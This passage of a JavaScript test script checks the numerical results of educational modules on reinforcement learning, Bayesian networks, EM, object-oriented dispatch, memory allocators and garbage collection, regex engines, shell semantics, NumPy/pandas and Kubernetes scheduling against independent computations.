  eq('steps beside the ledge on the greedy paths: SARSA 1, Q-learning 5', r.adj, [1, 5]);
  { let all = true; for (let s = 1; s <= 5; s++) { const t = P.td('q', { seed: s, eps: 0.2, episodes: 1500 }); if (t.final.ret !== -8 || !t.final.done) all = false; } eq('Q-learning with ε = 0.2 learns the optimal −8 path for 5 seeds', all, true); }
  eq('online returns over 20 seeds: SARSA better than Q-learning', r.means[1] > r.means[0], true);
  close('mean last-100 return, Q-learning (20 seeds)', r.means[0], -17.7, 0.05); close('mean last-100 return, SARSA (20 seeds)', r.means[1], -16.07, 0.05);
  eq('updates: Q-learning −3 → −5; TD(0) 0 → 1.75', r.upd, [-5, 1.75]);
  close('discounted return −1, −1, −1, 10 at γ = 0.9', r.disc, -1 - 0.9 - 0.81 + 7.29, 1e-12);
  eq('bandit: greedy regret ≫ ε-greedy; ε-greedy picks the best arm ≥ 85% late', [r.bandit[0][1] > 5 * r.bandit[1][1], r.late >= 0.85], [true, true]);
  const b = G('bayesian-networks'), B = P.OUTAGE;
  { const pr = (v, val, a) => { const n = B.nodes[v], p = n.cpt[n.parents.map(x => a[x] ? 'T' : 'F').join('')]; return val ? p : 1 - p; };
    const all = []; for (let m = 0; m < 32; m++) { const a = {}; B.order.forEach((v, i) => a[v] = !!(m >> i & 1)); all.push([a, B.order.reduce((s, v) => s * pr(v, a[v], a), 1)]); }
    const q = (x, ev) => { let num = 0, den = 0; all.forEach(([a, p]) => { if (Object.keys(ev).every(k => a[k] === ev[k])) { den += p; if (a[x]) num += p; } }); return num / den; };
    const want = [q('Deploy', { Alert: true }), q('Deploy', { Alert: true, Tickets: true }), q('Deploy', { Alert: true, Power: true }), q('Down', { Alert: true }), q('Deploy', { Power: true })];
    eq('posteriors match an independent 32-row joint table', b.post.map((v, i) => Math.abs(v - want[i]) < 1e-12), [true, true, true, true, true]);
    close('sum of the joint table', all.reduce((s, [, p]) => s + p, 0), 1, 1e-12); }
  close('P(Down) by hand', b.pDown, 0.02 * 0.1 * 0.95 + 0.02 * 0.9 * 0.9 + 0.98 * 0.1 * 0.4 + 0.98 * 0.9 * 0.01, 1e-12);
  close('P(Alert) by hand', b.pA, b.pDown * 0.9 + (1 - b.pDown) * 0.05, 1e-12);
  eq('posteriors rounded: 0.376, 0.609, 0.105, 0.560, 0.100; 10 parameters', [b.post.map(v => +v.toFixed(3)), b.params], [[0.376, 0.609, 0.105, 0.56, 0.1], 10]);
  eq('d-separation answers: yes, no, yes, no, yes', b.ds, [true, false, true, false, true]);
  { const R = P.rng(31); let ve = true, ds = true, n = 0;
    for (let k = 0; k < 60; k++) { const bn = P.randomBN(R, 5 + Math.floor(R() * 2)), vs = bn.order;
      const X = vs[Math.floor(R() * vs.length)], ev = {}; vs.forEach(v => { if (v !== X && R() < 0.3) ev[v] = R() < 0.5; });
      if (P.margin(bn, ev) > 1e-12 && Math.abs(P.eliminate(bn, X, ev).p - P.enumerate(bn, X, ev).p) > 1e-9) ve = false;
      for (let t = 0; t < 6; t++) { const x = vs[Math.floor(R() * vs.length)], y = vs[Math.floor(R() * vs.length)]; if (x === y) continue; const Z = vs.filter(v => v !== x && v !== y && R() < 0.35); n++; if (P.dsep(bn, x, y, Z) !== P.numericIndep(bn, x, y, Z)) ds = false; } }
    eq(`60 random networks: variable elimination = enumeration; d-separation = numeric independence on ${n} queries`, [ve, ds], [true, true]); }
  eq('sampling (10 000): rejection, likelihood weighting and Gibbs within 0.03 of the exact 0.376', b.samp.filter((v, i) => i !== 1).map(v => Math.abs(v - b.post[0]) < 0.03), [true, true, true]);
  eq('rejection keeps ≈ N·P(Alert) samples (within 4σ)', Math.abs(b.samp[1] - 10000 * b.pA) < 4 * Math.sqrt(10000 * b.pA * (1 - b.pA)), true);
  const m = G('gaussian-mixtures-em');
  close('hand E-step: γ(x = 4) = e^(−0.5) / (e^(−0.5) + e^(−1.125))', m.r0[2], Math.exp(-0.5) / (Math.exp(-0.5) + Math.exp(-1.125)), 1e-12);
  { const g1 = m.r0, N1 = g1.reduce((s, v) => s + v, 0), mu1 = P.TINY.reduce((s, x, i) => s + g1[i] * x, 0) / N1; close('hand M-step μ₁ = Σγx / Σγ', m.th1[0][1], mu1, 1e-12); eq('log-likelihood rises after one hand iteration', m.llTiny[1] > m.llTiny[0], true); }
  eq('EM on 300 points: weights ≈ 0.6/0.4 (±0.07), means ≈ 2/6 (±0.25), σ ≈ 0.8/1.2 (±0.15)', [Math.abs(m.th[0][0] - 0.6) < 0.07, Math.abs(m.th[0][1] - 2) < 0.25, Math.abs(m.th[1][1] - 6) < 0.25, Math.abs(Math.sqrt(m.th[0][2]) - 0.8) < 0.15, Math.abs(Math.sqrt(m.th[1][2]) - 1.2) < 0.15], [true, true, true, true, true]);
  eq('BIC chooses k = 2; ℓ increases with k', [m.bestK, m.lls.every((v, i) => !i || v >= m.lls[i - 1] - 1e-6)], [2, true]);
  { let mono = true, sum1 = true; for (let s = 1; s <= 8; s++) { const d = P.gaussData(s, [[0.5, 0, 1], [0.3, 3, 0.5], [0.2, 7, 2]], 200); for (let k = 1; k <= 4; k++) { const e = P.em(d.x, k); e.hist.forEach((h, i) => { if (i && h.ll < e.hist[i - 1].ll - 1e-9) mono = false; }); P.eStep(d.x, e.th).forEach(r => { if (Math.abs(r.reduce((a, c) => a + c, 0) - 1) > 1e-9) sum1 = false; }); } }
    eq('32 EM runs on random mixtures: log-likelihood never decreases; responsibilities sum to 1', [mono, sum1], [true, true]); }
  { const x = P.DATA.x, n = x.length, mu = x.reduce((a, c) => a + c, 0) / n, v = x.reduce((a, c) => a + (c - mu) * (c - mu), 0) / n, e = P.em(x, 1); eq('k = 1: EM gives the sample mean and (biased) variance', [Math.abs(e.th[0][1] - mu) < 1e-9, Math.abs(e.th[0][2] - v) < 1e-9, e.th[0][0]], [true, true, 1]); }
  { const x = P.DATA.x, km = P.kmeans1(x, 2), c = km.c; const g0 = x.filter(v => Math.abs(v - c[0]) <= Math.abs(v - c[1])), g1 = x.filter(v => Math.abs(v - c[0]) > Math.abs(v - c[1])); close('k-means fixed point: centre = mean of its points', c[0], g0.reduce((a, b) => a + b, 0) / g0.length, 1e-9); void g1; }
}

// --- Programming foundations: vtables against a parent-walk lookup, C3 against Python's documented diamond MRO and its monotonicity, the Liskov counter-example; allocator invariants (blocks tile the heap, no adjacent free blocks) on random workloads, fragmentation arithmetic, reference counting and mark-sweep against reachability, Cheney as breadth-first order; regex NFA simulation and backtracking against JavaScript RegExp on random patterns, linear versus exponential growth on (a+)+b ---
{
  const G = id => VCS.content[id].G().verify, P = VCS.prog;
  const o = G('object-oriented-programming');
  { const look = (c, m) => { for (let k = c; k; k = P.SHAPES[k].parent) { const v = P.SHAPES[k].methods[m]; if (v) return v; if (v === null && !P.SHAPES[k].parent) return null; } return null; };
    let ok = true; Object.keys(P.SHAPES).forEach(c => ['area', 'describe', 'perimeter'].forEach(m => { if (o.vt[c][m] !== look(c, m)) ok = false; })); eq('each vtable slot = first implementation found walking up the parent chain', ok, true); }
  eq('Square inherits Rect.area and overrides describe; Shape is the only abstract class', [o.vt.Square.area, o.vt.Square.describe, o.abs], ['Rect.area', 'Square.describe', [true, false, false, false]]);
  close('Circle(1), Rect(2, 3), Square(2) areas: π, 6, 4', o.areas[0] + o.areas[1] + o.areas[2], Math.PI + 10, 1e-12);
  eq('C3 diamond Duck(Swimmer, Flyer) = Duck Swimmer Flyer Animal object (Python’s documented order for this shape)', o.dm, ['Duck', 'Swimmer', 'Flyer', 'Animal', 'object']);
  eq('C3 of F(D(A, B), E(B, C)) = F D A E B C object', o.dp, ['F', 'D', 'A', 'E', 'B', 'C', 'object']);
  { const R = P.rng(12); let ok = true, tried = 0;
    for (let t = 0; t < 300; t++) { const names = ['O', 'A', 'B', 'C', 'D', 'E', 'F'], bases = { O: [] }; for (let k = 1; k < names.length; k++) { const ps = names.slice(1, k).filter(() => R() < 0.4); bases[names[k]] = ps.length ? ps : ['O']; }
      let L; try { L = P.c3(bases, 'F'); } catch (e) { continue; } tried++;
      const pos = Object.fromEntries(L.map((c, k) => [c, k]));
      if (new Set(L).size !== L.length) ok = false; // each class once
      Object.keys(bases).forEach(c => { if (!(c in pos)) return; (bases[c]).forEach((p, k) => { if (!(pos[c] < pos[p])) ok = false; if (k && !(pos[bases[c][k - 1]] < pos[p])) ok = false; }); }); // subclasses first, local base order kept
      const sub = P.c3(bases, L[1]); let j = 0; L.forEach(c => { if (c === sub[j]) j++; }); if (j !== sub.length) ok = false; } // monotonic: a parent's MRO is a subsequence
    eq('C3 on random hierarchies: each class once, subclasses before bases, local order kept, monotonic', [ok, tried > 100], [true, true]); }
  eq('inconsistent X(P, Q), Y(Q, P), Z(X, Y) is rejected; depth-first visits Animal twice', [o.conflict, o.dfs.filter(c => c === 'Animal').length], [true, 2]);
  eq('Liskov: client expects 20; Rect 20, Square 16', o.lsp, [20, 20, 16]);

  const m = G('memory-management-gc');
  eq('fact(3): 3 calls, returns 6', [m.calls, m.ret], [3, 6]);
  eq('first fit places a b c d e f at 0 10 30 38 10 38 and g fails', m.ff, [0, 10, 30, 38, null, 10, null, 38, null]);
  eq('best fit places e at 50 and f at 10, g fails', m.bf, [0, 10, 30, 38, null, 50, null, 10, null]);
  eq('end state: first fit 22 free, largest 14, 2 holes; best fit 22 free, largest 12, 3 holes', [m.ffs.free, m.ffs.largest, m.ffs.holes, m.bfs.free, m.bfs.largest, m.bfs.holes], [22, 14, 2, 22, 12, 3]);
  close('external fragmentation 1 − 14/22', m.ffs.ext, 1 - 14 / 22, 1e-12);
  { const R = P.rng(4); let ok = true;
    for (const fit of ['first', 'best']) for (let t = 0; t < 200; t++) { const A = P.allocator(128, fit), live = []; let used = 0;
      for (let s = 0; s < 40; s++) { if (live.length && R() < 0.45) { const id = live.splice(Math.floor(R() * live.length), 1)[0]; A.free(id); } else { const id = 'x' + s, n = 1 + Math.floor(R() * 24); if (A.malloc(id, n) !== null) live.push(id); }
        const bl = A.blocks(); let at = 0; bl.forEach((b, k) => { if (b.start !== at || b.size <= 0) ok = false; at += b.size; if (k && b.free && bl[k - 1].free) ok = false; }); if (at !== 128) ok = false;
        if (bl.filter(b => !b.free).length !== live.length) ok = false; } }
    eq('random workloads: blocks tile the 128-unit heap exactly, no two free blocks adjacent, one block per live allocation', ok, true); }
  { const A = P.allocator(16); A.malloc('p', 4); A.free('p'); eq('double free is detected', A.free('p'), false); }
  eq('refcount: H, I freed; F, G leaked', [m.rc.freed, m.rc.leaked], [['H', 'I'], ['F', 'G']]);
  eq('mark-sweep marks the reachable set A B C D E and sweeps F G H I', [m.ms.marked.slice().sort(), m.ms.swept], [[...P.reachable(P.HEAP)].sort(), ['F', 'G', 'H', 'I']]);
  eq('Cheney to-space order A D B C E; reclaimed F G H I', [m.ch, m.rec], [['A', 'D', 'B', 'C', 'E'], ['F', 'G', 'H', 'I']]);
  { const R = P.rng(9); let ok = true;
    for (let t = 0; t < 300; t++) { const h = P.randomHeap(R, 10), live = P.reachable(h), ms = P.markSweep(h), ch = P.cheney(h), rc = P.refcount(h);
      if (ms.marked.length !== live.size || ms.marked.some(x => !live.has(x)) || ch.to.length !== live.size) ok = false;
      if (rc.freed.some(x => live.has(x))) ok = false; // refcounting never frees live objects
      const all = Object.keys(h.refs); if (rc.freed.length + rc.leaked.length !== all.length - live.size) ok = false; } // every dead object is freed or leaked in a cycle structure
    eq('random heaps: mark-sweep and Cheney keep exactly the reachable set; refcount never frees a live object', ok, true); }

  const r = G('regular-expressions');
  eq('c(a|o)+t: 8 tree nodes, 12 NFA states', [r.size, r.states], [8, 12]);
  eq('coat, cat, cooot match and ct does not, agreeing with RegExp', r.runs, [['coat', true, true], ['cat', true, true], ['ct', false, false], ['cooot', true, true]]);
  eq('active-state counts on coat: 1 5 7 7 1', r.traces[0], [1, 5, 7, 7, 1]);
  { const R = P.rng(3); let bad = 0; for (let k = 0; k < 2000; k++) { const p = P.randomRegex(R, 3), s = P.randomStr(R, Math.floor(R() * 7)), a = P.parse(p), js = new RegExp('^(?:' + p + ')$').test(s); if (P.nfaRun(P.thompson(a), s).match !== js || P.backtrack(a, s).match !== js) bad++; }
    eq('2000 random patterns × strings: NFA simulation and backtracking agree with JavaScript RegExp', bad, 0); }
  { const ok = ['[a-c]+x', '\\d\\d?-\\w+', '(ab|a)*b', 'x?y+?z', '[^0-9]+'].every(p => { const a = P.parse(p), nf = P.thompson(a); return ['abcx', '7-ok', '12-a_b', 'ababb', 'yz', 'xyyz', 'abc', 'a1', ''].every(s => nf && P.nfaRun(nf, s).match === new RegExp('^(?:' + p + ')$').test(s) && P.backtrack(a, s).match === new RegExp('^(?:' + p + ')$').test(s)); }); eq('classes, shorthands, lazy and optional quantifiers agree with RegExp', ok, true); }
  eq('(a+)+b backtracking steps 1,280 → 1,310,720 for n = 8 → 18; NFA 51 → 111', [r.rd[0].back, r.rd[5].back, r.rd[0].nfa, r.rd[5].nfa], [1280, 1310720, 51, 111]);
  eq('backtracking ×4 per two characters; NFA +12', r.rd.slice(1).map((x, k) => [x.back / r.rd[k].back, x.nfa - r.rd[k].nfa]), Array(5).fill([4, 12]));
  { let threw = 0; ['(ab', 'a)', '*a', '[ab'].forEach(p => { try { P.parse(p); } catch (e) { threw++; } }); eq('malformed patterns are rejected by the parser', threw, 4); }
}

// --- Programming tools: shell pipelines against direct computation, pipefail, && / || truth table, glob translation against an independent matcher, permission round trips; broadcasting against the stated rule and a naive implementation, strides and views, reductions, summation error; groupby, merge and pivot against brute force; scheduler feasibility and argmax, rolling-update invariants, the HPA formula, Service selection ---
{
  const G = id => VCS.content[id].G().verify, P = VCS.prgb;
  const sh = G('linux-shell');
  { const paths = P.LOG.filter(l => l.split(' ')[3] === '500').map(l => l.split(' ')[2]), cnt = {}; paths.forEach(p => cnt[p] = (cnt[p] || 0) + 1);
    const want = Object.entries(cnt).sort((a, b) => b[1] - a[1] || (a[0] < b[0] ? 1 : -1)).slice(0, 3).map(([p, c]) => c + ' ' + p);
    eq('pipeline grep 500 | cut | sort | uniq -c | sort -rn | head = direct count of failing paths', sh.out, want); }
  eq('stage line counts 6 6 6 3 3 3', sh.counts, [6, 6, 6, 3, 3, 3]);
  eq('grep with no match | wc -l: status 0, with pipefail 1', sh.st, [0, 1]);
  { let ok = true; for (const a of [0, 1]) for (const b of [0, 1]) for (const c of [0, 1]) { const r = P.andOr([['a', a], '&&', ['b', b], '||', ['c', c]]); const wantRan = ['a'].concat(a === 0 ? ['b'] : []).concat((a === 0 ? b : a) !== 0 ? ['c'] : []); const wantSt = (a === 0 ? b : a) !== 0 ? c : 0; if (JSON.stringify(r.ran) !== JSON.stringify(wantRan) || r.status !== wantSt) ok = false; }
    eq('a && b || c over all 8 status combinations (left to right, equal precedence)', ok, true); }
  { const rnd = (() => { let s = 7; return () => (s = (s * 1103515245 + 12345) % 2147483648) / 2147483648; })(); let ok = true; const al = 'ab.c1';
    for (let t = 0; t < 3000; t++) { const n = Array.from({ length: Math.floor(rnd() * 6) }, () => al[Math.floor(rnd() * al.length)]).join(''), pp = Array.from({ length: 1 + Math.floor(rnd() * 4) }, () => ['*', '?', 'a', 'b', '.', '[ab]', '[!a]', '[a-c]', '1'][Math.floor(rnd() * 9)]).join('');
      if (P.globRe(pp).test(n) !== P.globRec(pp, n)) ok = false; }
    eq('glob → regex translation agrees with an independent recursive matcher on 3000 cases', ok, true); }
  eq('globs: *.log, data?.csv, report-202[56].csv, .*', sh.globs.map(g => g[1]), [['app.log', 'error.log'], ['data1.csv', 'data2.csv'], ['report-2025.csv', 'report-2026.csv'], ['.env', '.hidden.log']]);
  { let ok = true; for (let m = 0; m < 512; m++) if (P.permOct(P.permStr(m)) !== m) ok = false; eq('permission string ↔ octal round trip for all 512 modes', ok, true); }
  eq('754 → rwxr-xr--, rw-r----- → 640, umask 022 → 644 / 755', sh.perm, ['rwxr-xr--', 0o640, 0o644, 0o755]);

  const np = G('numpy-pandas-vectorisation');
  eq('float64 (4, 3) strides (24, 8); transpose (8, 24); X[:, 1] = 4 6 8 2', [np.strides, np.tstr, np.col], [[24, 8], [8, 24], [4, 6, 8, 2]]);
  eq('column sums 20 20 24; centred columns sum to 0', [np.s, [0, 1, 2].map(j => np.C.reduce((a, r) => a + r[j], 0))], [[20, 20, 24], [0, 0, 0]]);
  eq('outer product (3, 1) × (1, 4)', np.outer, [[10, 20, 30, 40], [20, 40, 60, 80], [30, 60, 90, 120]]);
  eq('(4, 3) with (4,) fails; (4, 1) gives (4, 3)', [np.err, np.fix], [true, [4, 3]]);
  { const rnd = (() => { let s = 3; return () => (s = (s * 1103515245 + 12345) % 2147483648) / 2147483648; })(); let ok = true, both = 0;
    for (let t = 0; t < 400; t++) { const da = 1 + Math.floor(rnd() * 3), db = 1 + Math.floor(rnd() * 3), sa = Array.from({ length: da }, () => [1, 2, 3][Math.floor(rnd() * 3)]), sb = Array.from({ length: db }, () => [1, 2, 3][Math.floor(rnd() * 3)]);
      const want = (() => { const n = Math.max(da, db), o = []; for (let i = 0; i < n; i++) { const x = sa[da - n + i] ?? 1, y = sb[db - n + i] ?? 1; if (x !== y && x !== 1 && y !== 1) return null; o.push(Math.max(x, y)); } return o; })();
      if (JSON.stringify(P.bShape(sa, sb)) !== JSON.stringify(want)) ok = false;
      if (want) { both++; const A = P.nd(sa, i => i * 3 + 1), B = P.nd(sb, i => i * 7 - 2), r = P.bop(A, B, (x, y) => x * 10 + y); if (JSON.stringify(r.data) !== JSON.stringify(P.bopNaive(A, B, (x, y) => x * 10 + y))) ok = false;
        if (P.bView(A, want).strides.some((s, k) => { const src = sa[k - (want.length - da)]; return (src === undefined || src === 1) && want[k] > 1 && s !== 0; })) ok = false; } }
    eq('random shapes: result shape follows the rule, stride-0 broadcast equals the naive index rule, stretched axes have stride 0', [ok, both > 100], [true, true]); }
  eq('summation 0.1 × 10⁶: naive error ≈ 1.33e-6, pairwise and compensated 0', [Math.abs(np.sm[0] - 1.3329e-6) < 1e-9, np.sm[1], np.sm[2]], [true, 0, 0]);
  { const by = {}; P.SALES.forEach(r => by[r.region] = (by[r.region] || 0) + r.units); eq('groupby units = brute-force dict totals, keys sorted', np.g, Object.keys(by).sort().map(k => [k, by[k]])); }
  eq('revenue by region East 596, North 666, South 975', np.rev, [['East', 596], ['North', 666], ['South', 975]]);
  eq('left merge 8 rows, 2 with NaN manager; inner 6; outer 9', [np.lm, P.merge(P.SALES, P.MANAGERS, 'region').length, P.merge(P.SALES, P.MANAGERS, 'region', 'outer').length], [[8, 2], 6, 9]);
  { const pv = P.pivot(P.SALES, 'region', 'product', 'units'); let ok = true; pv.index.forEach((a, i) => pv.columns.forEach((b, j) => { const v = P.SALES.filter(r => r.region === a && r.product === b).reduce((s, r) => s + r.units, 0); if ((pv.values[i][j] ?? 0) !== v) ok = false; })); eq('pivot_table cells = filtered sums; total 460', [ok, pv.values.flat().reduce((s, v) => s + (v || 0), 0)], [true, 460]); }

  const k = G('kubernetes');
  eq('placements: api-1 b, api-2 a, db-0 b, worker-1 c, worker-2 a, cache-0 a, batch-1 Pending', k.nodes, ['node-b', 'node-a', 'node-b', 'node-c', 'node-a', 'node-a', null]);
  { const used = Object.fromEntries(P.NODES.map(n => [n.name, { cpu: 0, mem: 0 }])); let ok = true;
    P.schedule(P.NODES, P.PODS).forEach((l, i) => { const p = P.PODS[i], feas = P.NODES.filter(n => used[n.name].cpu + p.cpu <= n.cpu && used[n.name].mem + p.mem <= n.mem).map(n => n.name);
      if (JSON.stringify(feas) !== JSON.stringify(l.feasible)) ok = false; if (l.node) { if (l.scores.find(s => s[0] === l.node)[1] !== Math.max(...l.scores.map(s => s[1]))) ok = false; used[l.node].cpu += p.cpu; used[l.node].mem += p.mem; } else if (feas.length) ok = false;
      Object.values(used).forEach((u, j) => { if (u.cpu > P.NODES[j].cpu || u.mem > P.NODES[j].mem) ok = false; }); });
    eq('scheduler: feasible set = nodes with room, binds the max score, never over-commits requests', ok, true); }
  eq('free CPU after scheduling 1000 / 1000 / 500 m (2500 in total, none ≥ 2500)', k.free, [1000, 1000, 500]);
  eq('rollout n = 4: surge 1, unavailable 1, (peak, old, new, ready, available) per round', [k.surge, k.ro], [[1, 1], [[4, 4, 0, 0, 4], [5, 3, 1, 0, 3], [5, 2, 2, 1, 3], [5, 1, 3, 2, 3], [5, 0, 4, 3, 3], [4, 0, 4, 4, 4]]]);
  { let ok = true; for (let n = 1; n <= 20; n++) for (const [sp, up] of [[25, 25], [0, 25], [25, 0], [50, 50], [100, 0]]) { const s = P.pctUp(sp, n), u = P.pctDown(up, n); if (!s && !u) continue; const r = P.rolling(n, sp, up), L = r.steps[r.steps.length - 1];
      if (r.steps.some(x => x.peak > n + s || x.avail < n - u)) ok = false; if (L.old !== 0 || L.newReady !== n) ok = false; if (r.steps.length > 2 * n + 3) ok = false; }
    eq('rolling updates for n = 1…20 and 5 policies: Pods ≤ n + surge, ready ≥ n − unavailable, always complete', ok, true); }
  eq('surge rounds up, unavailable rounds down: 25% of 10 → 3 and 2', [P.pctUp(25, 10), P.pctDown(25, 10)], [3, 2]);
  eq('HPA: 4@90/60 → 6, 4@63/60 → 4 (tolerance), 4@20/60 → 2, 3@300/50 → 10 (max)', k.hpa, [6, 4, 2, 10]);
  eq('HPA 8 Pods at 30% vs 60% → 4; 5 Pods at 45% vs 50% → 5', [P.hpa(8, 30, 60), P.hpa(5, 45, 50)], [4, 5]);
  eq('Service endpoints: app=web → 3 ready incl. canary; with tier=front → 2', k.ep, [['web-7f9c-a', 'web-7f9c-b', 'web-canary'], ['web-7f9c-a', 'web-7f9c-b']]);
}

if (fails) { console.error(`\n${fails} check(s) failed, ${passes} passed.`); process.exit(1); }
console.log(`✔ ${passes} numerical checks passed.`);
